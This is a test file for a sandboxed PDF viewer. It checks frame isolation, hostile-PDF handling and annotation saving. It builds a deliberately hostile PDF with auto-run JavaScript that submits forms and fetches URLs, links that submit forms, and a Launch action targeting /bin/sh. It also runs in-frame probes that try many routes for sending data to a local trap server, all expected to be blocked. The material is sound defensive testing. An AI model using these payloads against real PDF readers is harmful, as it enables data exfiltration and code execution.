// PDF viewer in a sandboxed frame: isolation, hostile PDFs, and saving
// annotations through the shell's normal save path.
import fs from "node:fs";
import path from "node:path";
import {
  answerDialogs, close, corpus, dialogLog, expect, keep, open, save, snapshot, tabState, test, trap, trySave,
  viewerFrame, waitFor, workCopy,
} from "./helpers.mjs";

const minimal = path.join(corpus, "generated", "minimal.pdf");

/** Build a PDF from object bodies (object 1 must be the catalog). */
function buildPdf(objects) {
  let out = "%PDF-1.7\n";
  const offsets = [];
  objects.forEach((body, i) => {
    offsets.push(out.length);
    out += `${i + 1} 0 obj\n${body}\nendobj\n`;
  });
  const xref = out.length;
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (const offset of offsets) out += `${String(offset).padStart(10, "0")} 00000 n \n`;
  out += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

function hostilePdf(port) {
  const base = `http://127.0.0.1:${port}`;
  const js =
    `app.alert('pwned'); this.submitForm('${base}/submit'); app.launchURL('${base}/launch', true); ` +
    `this.getURL('${base}/geturl'); var x = new XMLHttpRequest(); x.open('GET','${base}/xhr'); x.send();`;
  const stream = "BT /F1 18 Tf 72 720 Td (Hostile PDF: click anywhere) Tj ET";
  return buildPdf([
    `<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R /AA << /WC 6 0 R /DC 6 0 R >> /Names << /JavaScript << /Names [(a) 6 0 R] >> >> >>`,
    `<< /Type /Pages /Kids [3 0 R] /Count 1 >>`,
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /Annots [7 0 R 8 0 R] /AA << /O 6 0 R /C 6 0 R >> >>`,
    `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`,
    `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>`,
    `<< /S /JavaScript /JS (${js}) >>`,
    `<< /Type /Annot /Subtype /Link /Rect [0 421 595 842] /Border [0 0 0] /A << /S /URI /URI (${base}/link) /Next << /S /SubmitForm /F (${base}/form) >> >> >>`,
    `<< /Type /Annot /Subtype /Link /Rect [0 0 595 420] /Border [0 0 0] /A << /S /Launch /F (/bin/sh) /Next 6 0 R >> >>`,
  ]);
}

test("script inside the PDF frame cannot reach the bridge, the shell, storage or the network", async ({ ctx }) => {
  const listener = await trap();
  try {
    const { result } = await open(ctx, workCopy(ctx, minimal, "probe.pdf"));
    const frame = await viewerFrame(ctx, result.id);
    const probe = await frame.evaluate(async (port) => {
      const attempt = (fn) => {
        try {
          return String(fn());
        } catch (err) {
          return `blocked:${err.name}`;
        }
      };
      const reach = async (url, init) => {
        try {
          await fetch(url, init);
          return "reached";
        } catch {
          return "blocked";
        }
      };
      const trapUrl = `http://127.0.0.1:${port}`;
      // Every way a page script could try to send something out.
      new Image().src = `${trapUrl}/img`;
      navigator.sendBeacon?.(`${trapUrl}/beacon`, "x");
      try {
        new WebSocket(`ws://127.0.0.1:${port}/ws`);
      } catch {
        /* blocked */
      }
      const xhr = new XMLHttpRequest();
      xhr.open("GET", `${trapUrl}/xhr`);
      try {
        xhr.send();
      } catch {
        /* blocked */
      }
      const link = document.createElement("link");
      link.rel = "stylesheet";
      link.href = `${trapUrl}/css`;
      document.head.append(link);
      const form = document.createElement("form");
      form.action = `${trapUrl}/form`;
      form.method = "post";
      document.body.append(form);
      form.submit();
      // Code injection routes.
      setTimeout("window.__probeEval = 1", 0);
      const inline = document.createElement("script");
      inline.textContent = "window.__probeInline = 1";
      document.body.append(inline);
      const remote = document.createElement("script");
      remote.src = `${trapUrl}/script.js`;
      document.body.append(remote);
      await new Promise((resolve) => setTimeout(resolve, 600));
      return {
        origin: self.origin,
        bridge: typeof window.localstudio,
        parentBridge: attempt(() => typeof window.parent.localstudio),
        parentDom: attempt(() => window.parent.document.title),
        topNavigate: attempt(() => (window.top.location.href = `${trapUrl}/top`)),
        popup: attempt(() => window.open(`${trapUrl}/popup`)),
        cookies: attempt(() => document.cookie),
        database: attempt(() => typeof indexedDB.open("x")),
        external: await reach(`${trapUrl}/fetch`, { mode: "no-cors" }),
        internet: await reach("https://example.com/", { mode: "no-cors" }),
        shellPage: await reach("/app/index.html"),
        otherFiles: await reach("/file/000000000000000000000000?t=x"),
        injected: window.__probeEval || window.__probeInline ? "ran" : "blocked",
        // Its own library files are the one thing it may load.
        ownLibrary: await reach(new URL("../build/pdf.mjs", location.href)),
      };
    }, listener.port);
    expect(probe).toEqual({
      origin: "null",
      bridge: "undefined",
      parentBridge: "blocked:SecurityError",
      parentDom: "blocked:SecurityError",
      topNavigate: "blocked:SecurityError",
      popup: "null",
      cookies: "blocked:SecurityError",
      database: "blocked:SecurityError",
      external: "blocked",
      internet: "blocked",
      shellPage: "blocked",
      otherFiles: "blocked",
      injected: "blocked",
      ownLibrary: "reached",
    });
    expect(listener.hits).toEqual([]);
    expect(frame.url()).toMatch(/\/pdfjs\/web\/viewer\.html$/); // no path, no token, no file name
    expect(await ctx.page.evaluate((id) => window.lsTest.frameOf(id).getAttribute("sandbox"), result.id)).toBe("allow-scripts");
    expect(ctx.app.windows()).toHaveLength(1);

    const headers = await ctx.page.evaluate(async () => (await fetch("/pdfjs/web/viewer.html")).headers.get("content-security-policy"));
    expect(headers).toMatch(/default-src 'none'/);
    expect(headers).toMatch(/sandbox allow-scripts$/);
    expect(headers).not.toMatch(/'unsafe-eval'|script-src[^;]*unsafe-inline|\*/);
    await close(ctx, result.id);
  } finally {
    await listener.close();
  }
});

test("a hostile PDF (JavaScript actions, submit, launch, links) does nothing", async ({ ctx }) => {
  const listener = await trap();
  try {
    const file = path.join(ctx.work, "hostile.pdf");
    fs.writeFileSync(file, hostilePdf(listener.port));
    const before = fs.readFileSync(file);
    const { result, tab } = await open(ctx, file);
    expect(tab.loaded, tab.error || "").toBe(true);
    expect(tab.pages).toBe(1);
    const frame = await viewerFrame(ctx, result.id);
    expect((await frame.evaluate(() => window.lsViewer.state())).scripting).toBe(false);
    await expect(frame.locator(".textLayer", { hasText: "Hostile PDF" })).toBeVisible();

    // Click the web link (top half) and the launch link (bottom half).
    const page = frame.locator(".page").first();
    const box = await page.boundingBox();
    await ctx.page.mouse.click(box.x + box.width / 2, box.y + 60);
    await frame.evaluate(() => document.querySelector("#viewerContainer").scrollBy(0, 100000));
    const lower = await page.boundingBox();
    await ctx.page.mouse.click(lower.x + lower.width / 2, lower.y + lower.height - 60);
    await ctx.page.waitForTimeout(1200);
    expect(listener.hits).toEqual([]);
    expect(frame.url()).toMatch(/\/pdfjs\/web\/viewer\.html$/);
    expect(ctx.app.windows()).toHaveLength(1);
    expect((await snapshot(ctx)).engine.state).not.toBe("crashed");
    const links = await frame.evaluate(() => [...document.querySelectorAll(".annotationLayer a")].map((a) => a.getAttribute("href")));
    expect(links.length).toBeGreaterThan(0);
    expect(links.every((href) => !href)).toBe(true);
    await close(ctx, result.id);
    expect(fs.readFileSync(file).equals(before)).toBe(true);
  } finally {
    await listener.close();
  }
});

/** Add a free-text annotation the way a user does: pick the tool, click the page, type. */
async function annotate(ctx, id, text) {
  const frame = await viewerFrame(ctx, id);
  await frame.locator("#editorFreeTextButton").click();
  const box = await frame.locator(".page").first().boundingBox();
  await ctx.page.mouse.click(box.x + box.width / 2, box.y + 120);
  await ctx.page.keyboard.type(text);
  await ctx.page.keyboard.press("Escape");
  await waitFor(ctx, id, "tab.dirty");
  return frame;
}

test("annotations are saved through the app: backup, atomic write, nothing written before Save", async ({ ctx }) => {
  const file = workCopy(ctx, minimal, "annotate.pdf");
  const original = fs.readFileSync(file);
  const { result, tab } = await open(ctx, file);
  expect(tab.dirty).toBe(false);
  await expect(ctx.page.locator("#save-btn")).toBeEnabled();
  await annotate(ctx, result.id, "LS-ANNOTATION");
  await expect(ctx.page.locator("#tabs .tab.is-dirty")).toHaveCount(1);
  expect(fs.readFileSync(file).equals(original)).toBe(true);

  const saved = await save(ctx, result.id);
  const onDisk = fs.readFileSync(file);
  expect(onDisk.equals(original)).toBe(false);
  expect(onDisk.subarray(0, 5).toString()).toBe("%PDF-");
  expect(onDisk.toString("latin1")).toContain("/FreeText");
  expect(saved.error).toBeFalsy();
  expect(fs.readFileSync(saved.backupPath).equals(original)).toBe(true);
  expect((await tabState(ctx, result.id)).dirty).toBe(false);
  keep("pdf", file, "annotated.pdf");
  await close(ctx, result.id);

  // The saved file opens again and still has its page.
  const again = await open(ctx, file);
  expect(again.tab.loaded).toBe(true);
  expect(again.tab.pages).toBe(1);
  await close(ctx, again.result.id);
});

test("the viewer's own save button goes through the app's save path", async ({ ctx }) => {
  const file = workCopy(ctx, minimal, "toolbar-save.pdf");
  const original = fs.readFileSync(file);
  const { result } = await open(ctx, file);
  const frame = await annotate(ctx, result.id, "via toolbar");
  await frame.locator("#downloadButton").click();
  await waitFor(ctx, result.id, "tab.lastSave && !tab.dirty");
  const state = await tabState(ctx, result.id);
  expect(fs.readFileSync(file).equals(original)).toBe(false);
  expect(fs.readFileSync(state.lastSave.backupPath).equals(original)).toBe(true);
  await close(ctx, result.id);
});

test("Save As writes a copy and leaves the original PDF untouched", async ({ ctx }) => {
  const file = workCopy(ctx, minimal, "copy-src.pdf");
  const original = fs.readFileSync(file);
  const { result } = await open(ctx, file);
  await annotate(ctx, result.id, "copy");
  const target = path.join(ctx.work, "copy-out.pdf");
  const outcome = await ctx.page.evaluate(([id, t]) => window.lsTest.saveAs(id, "saveas", t), [result.id, target]);
  expect(outcome.ok).toBe(true);
  await ctx.page.waitForFunction((t) => window.lsTest.snapshot().tabs.some((tab) => tab.path === t && tab.loaded), target);
  expect(fs.readFileSync(file).equals(original)).toBe(true);
  expect(fs.readFileSync(target).toString("latin1")).toContain("/FreeText");
  const snap = await snapshot(ctx);
  expect(snap.tabs.some((t) => t.path === file)).toBe(false);
  await close(ctx, snap.tabs.find((t) => t.path === target).id);
});

test("closing with 'Don't Save' leaves the PDF untouched; a file changed on disk is not overwritten without asking", async ({ ctx }) => {
  const file = workCopy(ctx, minimal, "discard.pdf");
  const original = fs.readFileSync(file);
  let { result } = await open(ctx, file);
  await annotate(ctx, result.id, "discard me");
  await close(ctx, result.id, "discard");
  expect(fs.readFileSync(file).equals(original)).toBe(true);

  ({ result } = await open(ctx, file));
  await annotate(ctx, result.id, "conflict");
  const external = Buffer.concat([original, Buffer.from("\n% changed elsewhere\n")]);
  fs.writeFileSync(file, external);
  fs.utimesSync(file, new Date(), new Date(Date.now() + 5000));
  await answerDialogs(ctx, [1]); // Cancel
  expect((await trySave(ctx, result.id)).ok).toBe(false);
  expect((await dialogLog(ctx))[0].message).toMatch(/changed by another program/);
  expect(fs.readFileSync(file).equals(external)).toBe(true);
  await answerDialogs(ctx, [0]); // Overwrite
  const saved = await trySave(ctx, result.id);
  expect(saved.ok).toBe(true);
  expect(fs.readFileSync(saved.backupPath).equals(external)).toBe(true);
  await dialogLog(ctx);
  await close(ctx, result.id);
});

test("an unmodified PDF can be viewed and closed without any write", async ({ ctx }) => {
  const file = workCopy(ctx, minimal, "view-only.pdf");
  const stat = fs.statSync(file);
  const { result, tab } = await open(ctx, file);
  expect(tab.pages).toBe(1);
  const frame = await viewerFrame(ctx, result.id);
  await expect(frame.locator(".textLayer", { hasText: "LocalStudio PDF-MARKER" })).toBeVisible();
  await expect(frame.locator("#printButton")).toBeHidden();
  expect(await close(ctx, result.id, "ask")).toBe(true); // not dirty: no prompt
  expect(await dialogLog(ctx)).toEqual([]);
  expect(fs.statSync(file).mtimeMs).toBe(stat.mtimeMs);
});
